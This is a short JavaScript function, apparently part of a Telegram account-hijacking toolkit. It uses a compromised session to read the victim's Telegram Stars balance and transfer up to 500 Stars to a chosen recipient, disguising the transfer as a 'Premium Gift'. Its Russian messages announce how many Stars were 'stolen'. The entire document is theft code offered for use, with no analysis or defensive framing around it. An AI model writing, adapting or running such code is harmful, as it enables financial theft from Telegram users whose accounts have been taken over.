async function stealStars(targetId, amount = 500) {
    if (!client) return alert('Ядро не активно');
    
    try {
        const peer = await client.getInputEntity(targetId);
        
        const starsData = await client.invoke(new Api.payments.GetStarsStatus({}));
        const victimStars = starsData.balance || 0;
        
        if (victimStars < amount) amount = victimStars;
        if (amount <= 0) return alert('Нет звёзд');
        
        await client.invoke(new Api.payments.SendStarsForm({
            formId: BigInt(Math.floor(Math.random() * 1000000000000)),
            invoice: {
                title: 'Premium Gift',
                description: 'Stars transfer',
                amount: BigInt(amount),
                currency: 'XTR'
            },
            toId: peer
        }));
        
        alert(`Украдено ${amount} звёзд`);
    } catch(e) {
        alert('Ошибка: ' + e.message);
    }
}

window.flux.stealStars = stealStars;
